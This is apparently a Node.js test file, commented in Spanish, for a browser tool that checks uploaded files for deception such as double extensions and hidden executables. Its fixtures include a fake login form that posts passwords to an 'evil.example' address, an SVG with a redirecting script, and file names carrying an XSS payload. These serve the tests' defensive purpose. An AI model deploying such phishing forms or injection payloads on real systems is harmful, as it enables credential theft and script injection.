// EJECUTADO: código real de herramientas/verificador-archivos.html en DOM falso.
const test = require("node:test");
const assert = require("node:assert/strict");
const { cargar } = require("./cargar.js");

// Analiza un "archivo" (nombre + contenido) y devuelve lo que vería el usuario
function verificar(nombre, contenido) {
  const app = cargar("verificador-archivos.html");
  const bytes = typeof contenido === "string" ? new TextEncoder().encode(contenido) : Uint8Array.from(contenido);
  app.analizar(bytes, nombre, bytes.length);
  return { clase: app.ids.veredicto.className, texto: app.ids.veredicto.innerHTML, avisos: app.ids.avisos.innerHTML };
}

const LOGIN = '<html><body><form action="https://evil.example/robar"><input type="password"></form></body></html>';
const SVG = '<svg xmlns="http://www.w3.org/2000/svg"><script>location="https://evil.example"</script></svg>';

for (const [nombre, contenido] of [["factura.html", LOGIN], ["factura.htm", LOGIN], ["pago.xhtml", LOGIN],
                                   ["recibo.shtml", LOGIN], ["aviso.mht", LOGIN], ["logo.svg", SVG]]) {
  test(nombre + ": nunca «sin señal de engaño»; ámbar con aviso de contenido activo", () => {
    const r = verificar(nombre, contenido);
    assert.doesNotMatch(r.texto, /sin señal de engaño/, r.texto);
    assert.equal(r.clase, "veredicto v-neutro");
    assert.match(r.texto, /contenido activo/);
  });
}
test(".mht: el veredicto lo nombra como página web empaquetada, no solo 'contenido activo'", () => {
  const r = verificar("aviso.mht", LOGIN);
  assert.match(r.texto, /página web empaquetada/);
  assert.match(r.texto, /página web COMPLETA/);
  assert.match(r.texto, /Microsoft Edge/);
});
test("control: un .txt sigue siendo neutro y coherente", () => {
  const r = verificar("notas.txt", "hola");
  assert.match(r.texto, /Coherente, sin señal de engaño/);
});
test("control: un .pdf auténtico sigue en verde con su aviso de contenido activo", () => {
  const r = verificar("doc.pdf", "%PDF-1.7\n");
  assert.equal(r.clase, "veredicto v-ok");
  assert.match(r.avisos, /contenido activo/);
});
test("control: un .html con un ejecutable dentro sigue en rojo", () => {
  const r = verificar("factura.html", [0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);
  assert.equal(r.clase, "veredicto v-mal");
});

// ---- A6: el nombre del archivo lo elige el atacante: se escapa ----
test("A6: un nombre con HTML no inyecta etiquetas (doble extensión y firma que no casa)", () => {
  const MZ = [0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00];
  for (const nombre of ["factura<img src=x onerror=alert(1)>.pdf.exe", "x.p<b>df", "informe.<i>x</i>"]) {
    const r = verificar(nombre, MZ);
    assert.doesNotMatch(r.texto + r.avisos, /<img|<b>df|<i>x/, nombre);
  }
  assert.match(verificar("factura<b>.pdf.exe", MZ).texto, /factura&lt;b&gt;\.pdf\.exe/);
});
